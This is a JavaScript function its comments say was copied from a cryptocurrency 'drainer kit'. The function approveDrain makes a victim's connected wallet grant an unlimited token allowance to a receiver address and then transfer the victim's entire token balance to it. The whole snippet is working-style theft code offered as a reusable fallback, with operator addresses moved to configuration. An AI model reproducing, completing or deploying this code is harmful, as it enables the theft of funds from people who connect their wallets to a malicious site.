// approve fallback — copied from ~/drainer_kit/public/scripts/main.js (approveDrain)
// Sanitized: console removed, operator addresses -> CONFIG

export async function approveDrain(signer, provider, token, receiver) {
  const address = await signer.getAddress();
  const ethers = await import('https://esm.sh/ethers@5.7.2');
  const MAX_UINT256 = '0xffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffff';
  const iface = new ethers.utils.Interface(['function approve(address,uint256)', 'function transferFrom(address,address,uint256)']);
  await signer.sendTransaction({ to: token, data: iface.encodeFunctionData('approve', [receiver, MAX_UINT256]), gasLimit: 100000 });
  await new Promise(r => setTimeout(r, 2000));
  const bal = await new ethers.Contract(token, ['function balanceOf(address) view returns (uint256)'], provider).balanceOf(address);
  await signer.sendTransaction({ to: token, data: iface.encodeFunctionData('transferFrom', [address, receiver, bal]), gasLimit: 100000 });
}
